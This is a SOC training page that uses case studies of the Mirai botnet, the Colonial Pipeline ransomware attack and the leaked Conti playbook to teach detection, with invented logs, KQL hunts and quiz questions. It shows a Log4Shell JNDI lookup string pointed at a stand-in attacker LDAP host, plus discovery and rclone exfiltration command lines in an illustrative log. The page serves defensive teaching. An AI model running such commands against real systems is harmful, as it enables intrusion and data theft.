---
title: "Case Studies — Mirai, the Colonial Pipeline Ransomware Attack and the Leaked Conti Playbook"
tags:
  - training
  - blue-team
  - soc
  - threat-actors
  - ransomware
  - botnet
  - case-study
---

# Case Studies — Mirai, the Colonial Pipeline Ransomware Attack and the Leaked Conti Playbook { #mirai-colonial-conti }

!!! abstract "What this page covers"
    The second page of the last foundations section. The previous page sorted attackers into types and split attacks into **opportunistic** and **targeted**; this page makes those ideas concrete with three real cases. **Mirai** is the classic opportunistic attacker: an IoT botnet whose source code was published in 2016 and whose descendants still scan the whole internet, mass-exploit new vulnerabilities (Log4Shell in late 2021 is the classic example) and launch record DDoS attacks — with a Zeek and firewall walk-through of what Mirai looks like from outside your network and from an infected device inside it, a KQL hunt, and the response for an infected camera. The **Colonial Pipeline** attack (May **2021**) shows how one leaked password on a forgotten VPN account without MFA turned into a fuel crisis on the US East Coast — with a corrected timeline, the ransom and its partial recovery, what a SOC could have caught (a dormant account logging in, with the VPN, NPS 6272 and 4624 events explained), and the lessons on account lifecycle, MFA and IT/OT dependency. The **leaked Conti playbook** (2021) shows how ordinary the tradecraft of a successful ransomware crew is: eight steps from Google research to ransomware, mapped to MITRE ATT&CK; the tools they used (AdFind, Seatbelt, SharpView, SharpChrome, GMER, Armitage, Cobalt Strike, AnyDesk/Atera, SMBAutoBrute) and how each shows up in process, service and Kerberos logs (4688/Sysmon 1, 4769, 7045); and a hunting checklist. The 2026 view covers Mirai's descendants (Aisuru and the 2025 record attacks), IoT security laws, what happened to DarkSide and Conti's successors (Black Basta, Royal/BlackSuit/Chaos), later leaks of criminal chats and panels, and the abuse of remote-management tools.

!!! note "Labels"
    **[Supplement]** = practical material you need to know, **[Correction]** = a commonly repeated claim that is wrong or outdated, **[Changed]**/**[Caution]** = what has changed recently and what is risky to do the old way. The organisation (Harbourline Logistics), hostnames, users, domains (`.example`), IP addresses (documentation and private ranges), log lines, alert data and queries are invented for illustration. The three real cases are described from public reporting in general terms; no real malicious domains, hashes or working exploit code appear on this page.

## The 8 key points { #key-points }

1. **Case studies turn "attacker types" into patterns you can recognise.** Each case here teaches one shape of attack: Mirai = mass, automated, opportunistic; Colonial Pipeline = a small mistake exploited by a criminal crew with outsized real-world impact; Conti = what ransomware operators actually do once inside.
2. **Mirai** infects internet-connected devices — cameras, DVRs, routers, NAS boxes — mostly by trying **default or weak passwords** and, in later variants, **known exploits**. Each device is weak, but **hundreds of thousands together** give huge bandwidth for scanning, mass exploitation, DDoS, spam and fraud. Its code was published in 2016, so many groups run their own versions.
3. For a SOC, Mirai-type activity appears in two ways: as **background noise** hitting your internet-facing systems (scans and exploit attempts that should fail), and, more seriously, as **your own device** scanning outward because it was infected. The second is a real incident.
4. **Colonial Pipeline (2021)** began with a **leaked password** for a **VPN account that should have been disabled** and had **no MFA**. Data was stolen, ransomware hit the IT network, and the company **shut down the whole pipeline** as a precaution — causing fuel shortages, panic buying and flight disruption. The ransom was paid; US authorities later recovered most of the bitcoin.
5. The lessons from Colonial are not exotic: **disable unused accounts**, require **MFA on all remote access**, understand **how IT systems your operations depend on** can force an OT shutdown, and prepare **crisis communication** — public panic made the impact much worse.
6. **The leaked Conti playbook** showed that a very successful ransomware crew used mostly **built-in Windows commands, free penetration-testing tools and stolen credentials**, not zero-days. The playbook was detailed enough for **amateur affiliates** to follow — which is exactly what made it dangerous.
7. The Conti workflow maps cleanly onto ATT&CK: research the victim → **discovery** (AV, users, groups, domain, shares, trusts) → **credential access** (Kerberoasting, LSASS dumping, NTDS) → **exfiltration** with rclone to cloud storage → staging the ransomware on **domain controller shares** → **disabling security tools** → encryption. Every step leaves traces a SOC can collect.
8. Know the tool names. If you see **AdFind, SharpView, Seatbelt, rclone, GMER, Cobalt Strike or an unexpected AnyDesk/Atera install** on a server, treat it as a possible ransomware precursor and **act fast** — but detect on behaviour too, because tools get renamed.

## Why this matters in a SOC { #why }

Abstract categories don't help much at 03:00 when one odd alert appears. What helps is a memory of **how real attacks unfolded**: "this looks like the start of a Conti-style intrusion" or "this camera is behaving like a Mirai bot". Case studies are the SOC's equivalent of air-crash investigation reports — pilots study accidents not because the same plane will crash the same way, but because the same **chains of small failures** keep recurring.

Each case also hands you ready-made detection ideas and arguments. Colonial Pipeline is the strongest argument you will ever have for "MFA on every remote access path" and "disable accounts at leaver time". The Conti playbook is effectively a list of use cases: if your SIEM can't see `nltest /domain_trusts`, a Kerberos ticket request with weak encryption for a service account, or `rclone` uploading 400 GB at night, you now know where the gaps are. And Mirai reminds you that the "unimportant" devices nobody manages — cameras, printers, building systems — are on your network too.

## Case study 1: Mirai — the opportunistic botnet { #mirai }

### What Mirai is and why it worked { #mirai-what }

Mirai ("the future" in Japanese) is malware for **Linux-based IoT devices**. It appeared in 2016 and became famous that autumn when botnets built from it launched some of the largest DDoS attacks seen up to then, including attacks on a well-known security journalist's website, on the French hosting company OVH, and on the DNS provider Dyn, which made many major websites unreachable for parts of the US for hours. Shortly afterwards, the author **published the source code** on a hacking forum. That is the key point: from then on, **anyone** could build a Mirai botnet, and many did — under names such as Satori, Okiru, Masuta, Moobot, and later many more.

Why IoT devices? Think of a city where millions of houses were sold with the **same front-door key**, and the owners never changed the locks. A burglar with the master key doesn't need skill — just time to walk the streets. IoT devices have exactly the properties an opportunistic attacker loves:

- **Default or weak passwords** that owners never change (`admin/admin`, `root/12345`, vendor defaults).
- **Rarely or never patched** — many have no update mechanism or the vendor has stopped supporting them.
- **Always on and always connected**, often directly reachable from the internet (port-forwarded cameras and DVRs).
- **No security software**: no EDR, no antivirus, no logs that anyone reads.
- **Nobody notices** if they get a little slower.

Back to the technical reality — the original Mirai worked like this:

1. **Scan** random IPv4 addresses for Telnet on TCP **23** and **2323** (Active Scanning, T1595).
2. **Try a built-in list of about sixty default username/password pairs** (Brute Force: Password Guessing, T1110.001; Valid Accounts: Default Accounts, T1078.001).
3. **Report** working credentials to a "loader" server, which logs in and installs the bot binary for that CPU type.
4. The bot **kills competing malware** and services on the device (to keep it for itself), hides its process name, and then **scans for more victims** — so the botnet grows like a worm.
5. Bots **wait for commands** from the command-and-control server: attack this target with this kind of flood.

Later variants added **exploits for known vulnerabilities** in routers, cameras and web software (Exploit Public-Facing Application, T1190), so they no longer needed weak passwords. Whenever a big new vulnerability is published, Mirai-family botnets are usually among the first to scan for it. In December 2021, within hours of the Log4j vulnerability ("Log4Shell") becoming public, botnets were spraying exploit strings at every web server they could find.

### What a botnet is used for { #mirai-uses }

| Use | How it works | ATT&CK | Who is hurt |
| --- | --- | --- | --- |
| Fast, distributed scanning | Thousands of IPs scan in parallel, so the whole IPv4 space can be swept quickly and blocklists can't keep up | T1595 | Everyone with an internet-facing service |
| Mass exploitation | The same exploit is fired at every host that answers; successful hits become new bots or are sold | T1190 | Unpatched systems, often within hours of disclosure |
| DDoS | All bots flood one target with traffic at once | T1498 (network), T1499 (endpoint/application) | The target, and sometimes its ISP or DNS provider |
| Spam and fraud | Bots send e-mail, click ads, or act as **residential proxies** so criminals' traffic looks like home users | T1584.005 (attacker's view: Compromise Infrastructure: Botnet), T1090 Proxy | Ad networks, login services, anyone fighting credential stuffing |

Notice the last row: a device in your network can be used as a **proxy** for other criminals. If it is, logins to someone else's bank or e-mail service will appear to come from **your** IP addresses.

### What Mirai looks like from outside: background noise { #mirai-outside }

Your internet-facing firewall sees Mirai-family scanning every day. An invented firewall log, three lines:

```text
2026-03-10T02:14:07Z fw-edge-01 DENY TCP 203.0.113.45:51022 -> 192.0.2.20:23   flags=S rule=default-deny
2026-03-10T02:14:07Z fw-edge-01 DENY TCP 203.0.113.45:51023 -> 192.0.2.21:2323 flags=S rule=default-deny
2026-03-10T02:14:08Z fw-edge-01 DENY TCP 198.51.100.9:40110 -> 192.0.2.20:23   flags=S rule=default-deny
```

Field by field:

- `2026-03-10T02:14:07Z` — timestamp in UTC (the `Z`).
- `fw-edge-01` — which firewall logged it.
- `DENY` — the connection was blocked. Good.
- `TCP 203.0.113.45:51022 -> 192.0.2.20:23` — source IP and port → destination IP and port. Port `23` and `2323` are Telnet, the classic Mirai targets.
- `flags=S` — only a SYN packet: the scanner was knocking on the door, not talking.
- `rule=default-deny` — no rule allows Telnet in, so the default rule dropped it.
- Two different destinations one second apart from the same source, and a second source a second later: **sweeping**, not targeting.

The SOC's job here is **not** to investigate each line; there are millions. It is to make sure such scans **keep failing** — no Telnet exposed, no default passwords, internet-facing devices patched — and to watch for the rare case where one **succeeds**.

An exploit attempt against a web server looks different. An invented Zeek `http.log` entry (simplified) from the Log4Shell wave:

```text
ts=2021-12-11T04:22:51Z  id.orig_h=198.51.100.140  id.resp_h=192.0.2.30  method=GET  host=192.0.2.30
uri=/  user_agent=${jndi:ldap://203.0.113.77:1389/Basic/Command/Base64/<encoded-command>}  status_code=200
```

- `host=192.0.2.30` — the request names an IP, not your website: the attacker is spraying address ranges.
- `uri=/` — the exploit isn't in the URL; it is hidden in a header.
- `user_agent=${jndi:ldap://...}` — the Log4Shell pattern. A vulnerable Java application that logs the User-Agent would try to fetch code from the attacker's LDAP server at `203.0.113.77:1389`. The `<encoded-command>` part (removed here) usually carried a downloader for a Mirai-type bot or a coin-miner.
- `status_code=200` — the web server answered normally. That **does not** mean the exploit worked; the question is whether the server then made an **outbound** connection to `203.0.113.77:1389`. That is what you check next in `conn.log`.

### What Mirai looks like from inside: your own device is a bot { #mirai-inside }

The serious case is when the scanning comes **from** your network. An invented Zeek `conn.log` excerpt (tab-separated in reality, simplified here) for Harbourline's warehouse DVR `10.40.8.21`:

```text
ts                    id.orig_h    id.orig_p  id.resp_h       id.resp_p  proto  conn_state  orig_bytes  resp_bytes
2026-03-10T02:30:01Z  10.40.8.21   41822      203.0.113.12    23         tcp    S0          0           0
2026-03-10T02:30:01Z  10.40.8.21   41823      198.51.100.201  23         tcp    REJ         0           0
2026-03-10T02:30:01Z  10.40.8.21   41824      203.0.113.250   2323       tcp    S0          0           0
2026-03-10T02:30:02Z  10.40.8.21   41825      198.51.100.33   23         tcp    SF          112         640
```

- `id.orig_h=10.40.8.21` — the connection **starts** at our DVR. A DVR has no business opening Telnet connections to the internet.
- `id.resp_h` — a different random external address on each line: scanning behaviour.
- `id.resp_p=23 / 2323` — Telnet again.
- `conn_state` — `S0` means a SYN was sent but nothing came back (no host there), `REJ` means the far end refused, `SF` means a normal, completed connection. The last line is worrying: the DVR **logged in** somewhere and exchanged data (`orig_bytes=112`, `resp_bytes=640`) — it may have just infected another device.
- Hundreds of such lines per minute are typical.

A KQL hunt in Kibana for internal hosts behaving like this (KQL itself was covered on the Kibana and KQL page of the previous section):

```text
event.dataset : "zeek.conn" and source.ip : 10.0.0.0/8 and destination.port : (23 or 2323) and not destination.ip : 10.0.0.0/8
```

Token by token:

- `event.dataset : "zeek.conn"` — only Zeek connection records.
- `and source.ip : 10.0.0.0/8` — the connection was started by an internal address (KQL understands CIDR ranges on IP fields).
- `and destination.port : (23 or 2323)` — to Telnet ports.
- `and not destination.ip : 10.0.0.0/8` — going out to the internet, not to internal hosts.

In Discover you would then add `source.ip` as a column or open the field's top values. The result looks like:

```text
source.ip       count (last 24 h)
10.40.8.21      48,912
10.40.8.33      11      (an engineer's legitimate Telnet to a supplier's test box — check, then document)
```

One device with tens of thousands of outbound Telnet attempts is almost certainly infected. A more general version of this hunt is "internal hosts contacting more than *N* distinct external IPs on the same port per hour" — a **fan-out** anomaly that also catches variants scanning other ports.

### Responding to an infected IoT device { #mirai-response }

1. **Contain** — move the device to a quarantine VLAN or block it at the switch or firewall. Many IoT devices can't be "cleaned" in place.
2. **Find out how it was reachable** — was Telnet or the web interface port-forwarded from the internet? Was the password the default?
3. **Rebuild** — original Mirai lived only in memory, so a reboot removed it — but the device was re-infected within minutes if the password stayed the same. Reset to factory settings, update firmware, **change the credentials**, disable Telnet.
4. **Look for lateral impact** — did it connect to other internal devices on Telnet/SSH (`SF` connections to internal IPs)? Were your IPs reported for abuse (DDoS, proxying)?
5. **Fix the class of problem** — inventory all IoT devices, put them in a separate segment that can't start connections to the internet except to their vendor's update service, and remove internet exposure.

## Case study 2: the Colonial Pipeline ransomware attack { #colonial }

### The company and why it mattered { #colonial-what }

Colonial Pipeline operates the largest refined-fuel pipeline system in the United States — roughly 5,500 miles (about 8,850 km) from Texas to the New York area — carrying around 45% of the fuel used on the East Coast: petrol, diesel and jet fuel. The attack itself was not technically special. What made it famous was the **choice of victim** and what followed in public.

**[Correction]** Some training material and articles date this attack to 2020. It happened in **2021**: initial access at the end of April 2021, ransomware on 7 May 2021.

### Timeline { #colonial-timeline }

| Date (2021) | What happened | ATT&CK |
| --- | --- | --- |
| 29 April | Attackers log in to the company's **VPN** with the password of an account that was **no longer in use** but had never been disabled, and that did **not require MFA**. The password was reportedly found in a batch of leaked credentials; whether it came from that employee or a reused password is not publicly known. | T1078 Valid Accounts, T1133 External Remote Services |
| Late April – early May | Around **100 GB** of data is stolen for extortion. Few further technical details have been made public. | Exfiltration (method not public) |
| 7 May, about 05:00 | An employee finds a **ransom note** on a control-room computer and alerts a supervisor. Within about an hour the company **halts the entire pipeline** — the first full shutdown in its decades of operation. The ransomware hit the **IT** network; the pipeline's operational technology (OT) was shut down as a **precaution**, partly because the company could not be sure the OT was safe and could not run business processes such as billing. | T1486 Data Encrypted for Impact; extortion |
| 7–8 May | The company pays a ransom of about **75 bitcoin** (roughly US$4.4 million at the time) and receives a decryption tool, which reportedly worked too slowly to be of much use. | — |
| 10 May | The FBI publicly states that the **DarkSide** ransomware-as-a-service operation was responsible. | — |
| 12 May | Restart of pipeline operations begins; normal service returns over the following days. Panic buying causes shortages at petrol stations across the South-East — in some areas most stations ran dry — prices reach multi-year highs, and some airports have fuel problems. | — |
| 7 June | The US Department of Justice announces it has seized **63.7 bitcoin** of the ransom (about US$2.3 million at that day's lower bitcoin price), having obtained access to the wallet the funds were moved to. | — |

### Reading the timeline as a defender { #colonial-lessons }

Walk through it as a chain of small failures, each of which could have broken the chain:

1. **An account that should not exist.** The VPN account belonged to a process or person that no longer needed it. Account lifecycle (disable at leaver time, regular access reviews) would have removed the door completely.
2. **No MFA on remote access.** A password alone — a "something you know" that had already leaked — was enough. MFA would very likely have stopped this attack at the first step.
3. **A login nobody noticed.** A dormant account suddenly logging in to the VPN is a classic, cheap detection (below).
4. **Data leaving unnoticed.** 100 GB leaving a network is a lot of traffic for an egress or proxy baseline.
5. **IT/OT dependency.** The pipeline control systems were reportedly not encrypted, but the business still had to stop because it could not trust its environment and depended on IT systems to operate commercially. Understanding these dependencies **before** an incident — which IT systems the operation needs, and how to run safely without them — is part of business continuity planning.
6. **Public panic.** The physical impact (empty petrol stations) came largely from public reaction. Crisis communication is part of incident response.

### What the SOC could have seen: a dormant account on the VPN { #colonial-detection }

An invented VPN log line at Harbourline, modelled on the same situation:

```text
2026-04-29T21:47:13Z vpn-gw-01 user=t.harlow src_ip=198.51.100.88 geo=NL auth=password mfa=none result=success assigned_ip=10.200.4.17
```

- `user=t.harlow` — the account. HR records say T. Harlow left the company eleven months ago.
- `src_ip=198.51.100.88` / `geo=NL` — the source address and its country; Harbourline has no staff there.
- `auth=password mfa=none` — the VPN profile for this account was never moved to the MFA-enforced group.
- `result=success` and `assigned_ip=10.200.4.17` — the attacker is now **inside**, with an internal address. Everything they do next will come from `10.200.4.17`.

If the VPN authenticates against Active Directory through RADIUS on a Windows Network Policy Server (NPS), Windows logs two more useful events:

- **Event 6272 — "Network Policy Server granted access to a user."** Written on the NPS server whenever a RADIUS request (here, the VPN login) is approved. It shows the user, the calling station (often the client's public IP), the NAS (the VPN gateway) and which network policy matched. It is the Windows-side proof that the VPN login succeeded. Attackers care because remote-access logins with valid accounts are their quietest way in; the matching **6273** ("denied access") shows password-guessing attempts.
- **Event 4624 — "An account was successfully logged on."** Written on the domain controller or server where the account authenticates. The **logon type** says how: type 3 (network), type 10 (Remote Desktop), and so on. After the VPN login you would expect 4624 events from `10.200.4.17` as the attacker starts touching file servers or RDP hosts — the first sign of hands-on activity inside.

The detection logic, in plain pseudo-logic:

```text
FOR each successful VPN login (vpn log result=success, or NPS 6272):
    last_seen = most recent previous successful login of this user (any source)
    IF last_seen is older than 60 days        -> alert "dormant account remote login"
    IF user is disabled in HR feed / leaver   -> alert, severity high
    IF mfa=none                               -> raise severity
    IF geo not in usual countries for user    -> raise severity
```

Line by line: the first line triggers on every successful remote login; the second looks up the account's history (which needs at least two or three months of login data in the SIEM); the third catches accounts that have been silent for a long time; the fourth joins with HR leaver data — the strongest signal; the last two add context to rank the alert. Even better than detecting this: run a **weekly report** of enabled accounts that haven't logged in for 90 days and of remote-access accounts without MFA, and get them fixed.

## Case study 3: the leaked Conti playbook { #conti }

### Background { #conti-background }

**Conti** was one of the most prolific ransomware operations of 2020–2022, run by the crew vendors track as **Wizard Spider** (CrowdStrike's name; ATT&CK group G0102, with the Conti ransomware as software S0575). It worked as a ransomware service with **affiliates** — partners who carry out intrusions with the group's tools and guides and share the ransom. Its victims included hospitals and, in 2021, Ireland's national health service (HSE); in 2022, government agencies in Costa Rica.

In **August 2021**, an affiliate who was unhappy about his share of a ransom **leaked the crew's training material**: step-by-step attack manuals, command lists and the tools that went with them. Cisco Talos translated the Russian-language material and published an analysis in September 2021. Its main finding was that the instructions were so thorough and detailed that **even amateur attackers** could carry out destructive ransomware attacks with them — a far lower barrier to entry than most people assumed.

**[Correction]** Don't confuse this with the **"Conti Leaks" of February 2022**, when a researcher angry at Conti's public support for Russia's invasion of Ukraine leaked the group's **internal chats and source code**. That second leak contributed to the brand's end; Conti shut down in May 2022 and its members moved to other operations.

So how sophisticated are these groups? The honest answer has two halves: **less than you might think** — no zero-days, mostly built-in commands and public tools — **but sophisticated enough to succeed often**, and that is what counts. The good news for defenders: ordinary techniques leave ordinary traces, and ordinary controls stop them.

### The playbook's workflow, mapped to ATT&CK { #conti-workflow }

| # | Step in the playbook | What the attacker does | ATT&CK |
| --- | --- | --- | --- |
| 1 | Research the victim | Search engines and company databases for revenue, size and sector, to set the ransom and decide if the target is worth it | T1591 Gather Victim Org Information, T1593 Search Open Websites/Domains |
| 2 | Enumerate with built-in commands and scripts | Which antivirus is installed, which users and groups exist (especially admins), domain structure | T1518.001 Security Software Discovery, T1087.002 Domain Account, T1069.002 Domain Groups |
| 3 | Get credentials | **Kerberoasting**, dumping LSASS memory with **Mimikatz**, exploiting known vulnerabilities, brute-forcing, stealing browser-saved passwords | T1558.003, T1003.001, T1210, T1110, T1555.003 |
| 4 | Find network shares | PowerShell scripts to list every share and its size — that is where the valuable data is | T1135 Network Share Discovery |
| 5 | Map trusts and take the domain | `nltest` to find domain trusts; copy the AD database (**NTDS.dit**) from a domain controller to get every password hash | T1482 Domain Trust Discovery, T1003.003 NTDS |
| 6 | Steal data | **rclone** to upload chosen folders to the **MEGA** cloud storage service | T1567.002 Exfiltration to Cloud Storage |
| 7 | Stage the ransomware | Copy the locker executable and batch files to **shares on domain controllers** so every machine can reach them | T1570 Lateral Tool Transfer, T1484.001 Group Policy Modification (when pushed by GPO) |
| 8 | Disable defences, then encrypt | Turn off antivirus with PowerShell, **GMER** and similar tools, then start the ransomware | T1562.001 Impair Defenses: Disable or Modify Tools, T1486 |

Compare this with the invented affiliate timeline on the previous page — it is the same shape, which is the point: once you know it, you recognise it.

### The tools and what they look like in your logs { #conti-tools }

| Tool | Legitimate purpose | What the attacker uses it for | Where you see it |
| --- | --- | --- | --- |
| **AdFind** | Free command-line Active Directory query tool for admins | Dump all users, computers, groups, trusts and subnets in seconds | Process creation (4688/Sysmon 1) with `adfind.exe` and LDAP filters in the command line; many LDAP queries from a workstation |
| **Seatbelt** | Open-source security-check tool used by penetration testers | Survey a host: installed AV, logged-on users, saved credentials, interesting files | .NET process with many check names as arguments; EDR detections |
| **SharpView** | .NET port of PowerView (from the PowerSploit toolkit) | Enumerate the domain and network: admins, sessions, shares | .NET process doing heavy LDAP/SMB enumeration; EDR detections |
| **SharpChrome** | Part of an open-source toolkit for testing Windows credential protection | Decrypt saved Chrome logins and cookies | Process reading browser profile files it doesn't own |
| **GMER** | Rootkit detector with a kernel driver | Use the driver to **kill security software** processes | New driver/service install (7045), security agent stopping |
| **Armitage** | Graphical front-end for Metasploit | Point-and-click exploitation and post-exploitation | Metasploit payloads and traffic; EDR detections |
| **Cobalt Strike** | Commercial red-team command-and-control framework | The main C2 "beacon" on compromised hosts, lateral movement | Beaconing traffic, named pipes, injected processes, service installs (7045) |
| **AnyDesk / Atera** | Legitimate remote-desktop and remote-management (RMM) software | **Persistence**: a second way back in that looks like IT support | New installation on servers, outbound connections to the vendor's cloud (Remote Access Tools, T1219) |
| **SMBAutoBrute** | Password-guessing script | Try common passwords against many accounts over SMB | Many failed logons (4625) across accounts from one host; lockouts (4740) |

Let's look at three of these traces in detail.

**Discovery commands (Event 4688 / Sysmon Event 1).** Event **4688** "A new process has been created" is written by Windows on each host whenever a process starts — but the **command line** is only included if the "Include command line in process creation events" policy is enabled. Sysmon's **Event ID 1** records the same thing with more detail (hashes, parent process, original file name). Attackers care because nearly everything they do in the discovery phase is a command, and these events record it. An invented sequence from one workstation:

```text
2026-05-14T22:03:10Z WS-FIN-017 4688 user=HARBOUR\a.mills parent=cmd.exe  cmd="nltest /domain_trusts /all_trusts"
2026-05-14T22:03:41Z WS-FIN-017 4688 user=HARBOUR\a.mills parent=cmd.exe  cmd="net group \"Domain Admins\" /domain"
2026-05-14T22:04:15Z WS-FIN-017 4688 user=HARBOUR\a.mills parent=cmd.exe  cmd="C:\Users\Public\af.exe -f \"(objectcategory=computer)\" -csv name operatingSystem"
2026-05-14T22:09:02Z WS-FIN-017 4688 user=HARBOUR\a.mills parent=powershell.exe cmd="C:\Users\Public\rc.exe copy \\FS-02\Finance mg:bk --max-age 1y --transfers 12 -q"
```

- Line 1: `nltest /domain_trusts /all_trusts` lists the domain trusts (T1482). Almost no finance user ever runs this.
- Line 2: `net group "Domain Admins" /domain` lists domain administrators — the accounts the attacker will hunt for (T1069.002).
- Line 3: `af.exe` with an LDAP filter `(objectcategory=computer)` and `-csv` output — this is **AdFind renamed** to `af.exe`, run from `C:\Users\Public`, a folder any user can write to. Sysmon's `OriginalFileName` field would still say `AdFind.exe`, which is why it is better to detect on that field and on behaviour than on the file name.
- Line 4: `rc.exe copy \\FS-02\Finance mg:bk ...` — this is **rclone** renamed: `copy` from a file share to a remote called `mg` (configured as MEGA), files changed in the last year, 12 parallel transfers, quiet mode (T1567.002).
- The **timing** (22:03–22:09, outside business hours), the **user** (finance, not IT) and the **sequence** (trusts → admins → computers → exfiltration within six minutes) together make this an incident, not a curiosity.

**Kerberoasting (Event 4769).** Event **4769** "A Kerberos service ticket was requested" is logged on domain controllers every time any account asks for a ticket to a service — so it is very common. Kerberoasting abuses this: any domain user can request tickets for service accounts, take them offline and crack the service account's password. The giveaway is a burst of requests from one user for many different services, especially with **ticket encryption type 0x17** (RC4), which attackers request because it cracks faster:

```text
2026-05-14T22:05:33Z DC-01 4769 account=a.mills@HARBOUR.EXAMPLE service=svc-sql01   ticket_encryption=0x17 client=10.30.2.117
2026-05-14T22:05:33Z DC-01 4769 account=a.mills@HARBOUR.EXAMPLE service=svc-backup  ticket_encryption=0x17 client=10.30.2.117
2026-05-14T22:05:34Z DC-01 4769 account=a.mills@HARBOUR.EXAMPLE service=svc-sharept ticket_encryption=0x17 client=10.30.2.117
```

Three service tickets in one second, all RC4, all from the same finance workstation (`10.30.2.117` = WS-FIN-017). Normal users request tickets for the services they use, in AES (`0x12`), spread over the day.

**Service installation (Event 7045).** Event **7045** "A service was installed in the system" is written to the System log when a new Windows service is created. GMER loads a kernel driver as a service; Cobalt Strike and PsExec-style lateral movement also create services. Attackers care because services run as SYSTEM and survive reboots. An invented example:

```text
2026-05-16T02:51:20Z FS-02 7045 service_name=kdrv7 image_path=C:\Windows\Temp\kdrv7.sys service_type="kernel mode driver" start_type="demand start"
```

A kernel driver with a random name, loading from `C:\Windows\Temp`, on a file server at 02:51 — followed a few minutes later by the EDR agent going silent — is the "disable defences" step happening in front of you.

### A hunting checklist based on the playbook { #conti-hunting }

A few KQL starting points, assuming Sysmon or EDR data in Elastic Common Schema fields:

```text
process.pe.original_file_name : ("AdFind.exe" or "rclone.exe") and not process.name : ("AdFind.exe" or "rclone.exe")
```

- Finds the two tools **running under a different name** — the renaming itself is suspicious.

```text
process.name : "nltest.exe" and process.command_line : *trusts*
```

- Domain-trust discovery; expect only a handful of hits from IT admins, which you can document and exclude by account.

```text
event.code : "7045" and winlog.event_data.ImagePath : (*\\Temp\\* or *\\Users\\Public\\* or *\\ProgramData\\*)
```

- New services loading from user-writable folders.

```text
process.name : ("AnyDesk.exe" or "AteraAgent.exe") and host.name : (DC-* or FS-* or SRV-*)
```

- Remote-management tools on servers. If your IT team doesn't use them, every hit is an incident; if it does, compare against the approved list.

Behind these queries sit the controls that blunt the whole playbook: MFA on remote access, a tiered admin model so domain admins never log on to workstations, LAPS for local admin passwords, strong service-account passwords (or group-managed service accounts) against Kerberoasting, **EDR tamper protection**, an allow-list for remote-management tools, and egress controls or alerts for bulk uploads to cloud storage.

## The 2026 view { #trends }

!!! success "[2026 Current] Still true"
    All three lessons hold. Mirai-family botnets still scan the internet continuously and mass-exploit new vulnerabilities within hours; leaked or stolen credentials on remote access without MFA are still among the most common ways into an organisation; and ransomware crews still rely mostly on built-in tools, free offensive tools and legitimate remote-management software rather than zero-days. The detections described here — dormant-account remote logins, fan-out scanning from internal devices, discovery bursts, Kerberoasting patterns, new services and RMM installs on servers — remain standard SOC use cases.

!!! info "[Changed] What has changed"
    - **Mirai's descendants got far bigger.** Mirai-derived botnets such as **Aisuru** (also called a "TurboMirai"-class botnet) launched a series of record DDoS attacks in 2025, peaking at about **29.7 Tbps** in Q3 2025 according to Cloudflare, from an estimated one to four million infected routers and IoT devices. These botnets are rented out as a service and also sell **residential proxy** access.
    - **IoT security became law in some places.** The UK banned universal default passwords on new consumer connectable products from April 2024; the EU Cyber Resilience Act brings security and vulnerability-reporting duties for products with digital elements, phased in from 2026; the US launched a voluntary "Cyber Trust Mark" label in 2025. Older devices already on your network are not covered.
    - **After Colonial Pipeline**, US regulators issued mandatory cybersecurity directives for pipeline operators (from 2021, renewed and revised since), and the government set up broader incident-reporting requirements for critical infrastructure (CIRCIA); check the current status of the CIRCIA rules, which were still being finalised. DarkSide disappeared in May 2021; its people are widely reported to have resurfaced in later operations (BlackMatter, and links to ALPHV/BlackCat have been reported).
    - **Conti's successors.** After Conti closed in 2022, its members spread out. **Black Basta** became one of the biggest operations until its own internal chats leaked in February 2025 and it fell apart. The **Quantum → Royal → BlackSuit** line had its infrastructure seized in a 2025 international operation, and Cisco Talos assessed with moderate confidence that the new **Chaos** group is a rebrand or contains former members. Others joined Akira and similar groups.
    - **More leaks of criminal internals.** Leaks like Conti's are no longer rare: Conti's chats (2022), Black Basta's chats (2025) and a leaked LockBit affiliate-panel database (2025) all gave defenders inside views. Read them through reputable analyses — the material itself can contain malware and personal data.
    - **RMM abuse exploded.** Legitimate remote-management tools (AnyDesk, Atera, ScreenConnect, and many others) are now one of the most common persistence methods in ransomware and help-desk scams. ATT&CK covers this under Remote Access Tools (T1219). Cobalt Strike use has declined after law-enforcement and vendor action against cracked copies in 2024, with crews moving to other C2 frameworks.
    - **ATT&CK version.** Technique IDs here were checked against the 2026 releases (v19 in April 2026 split the old Defense Evasion tactic into Stealth and Defense Impairment; v20 followed in October 2026). Always check current IDs when you map.

!!! warning "[Caution] What is wrong or risky to do the old way"
    - **Don't repeat the wrong year.** The Colonial Pipeline attack was in **2021**, not 2020. Wrong dates in a report undermine everything else in it.
    - **Don't detect tools only by file name.** Conti-style playbooks rename tools (`af.exe`, `rc.exe`). Use original file names, hashes, signatures, command-line patterns and behaviour.
    - **Don't block every RMM tool blindly — and don't ignore them either.** First find out which ones your IT and suppliers legitimately use, allow those, and alert on or block the rest.
    - **Don't assume a reboot cleans an IoT device.** Original Mirai lived in memory, but newer variants persist, and an unchanged password means instant re-infection.
    - **Don't count on paying a ransom to restore operations.** Colonial's decryptor was reportedly too slow to help; recovery came from its own backups and processes. Payment decisions are for executives and lawyers, and sanctions rules may forbid paying some groups.
    - **Don't download leaked attacker material onto work machines** to "read the playbook". Use published translations and analyses.

## Practice questions { #quiz }

### Question 1

Your SIEM shows that a building-management controller at `10.50.1.9` made 30,000 outbound connections to random internet addresses on TCP 23 in the last hour, mostly `S0`, a few `SF`. The facilities team says "it's just a heating controller, it doesn't matter". What is happening, why does it matter, and what do you do?

??? success "Answer and explanation"
    The pattern — one internal device, thousands of outbound Telnet connections to random external IPs, mostly unanswered (`S0`) with a few completed (`SF`) — is classic **Mirai-family bot behaviour**: the controller has been infected (probably via a default password or known exploit) and is **scanning for new victims** (T1595, T1110.001). It matters because (1) it is a compromised device inside your network that an attacker controls and could use to reach other internal systems, (2) your IP addresses are attacking others and may be blocklisted or reported, and (3) the same bot can be told to join DDoS attacks or act as a proxy for other criminals. Response: isolate it (quarantine VLAN or firewall block), check how it was reachable (port-forwarding? default credentials?), factory-reset, update firmware, change credentials and disable Telnet, review `SF` connections to see whether it infected anything else (including internal hosts), and fix the class of problem by putting building systems in a segment with no direct internet access. Document the device in the asset inventory if it wasn't there.

### Question 2

Explain how the Colonial Pipeline attack could have been stopped or detected at three different points, and name the evidence a SOC would look at for each.

??? success "Answer and explanation"
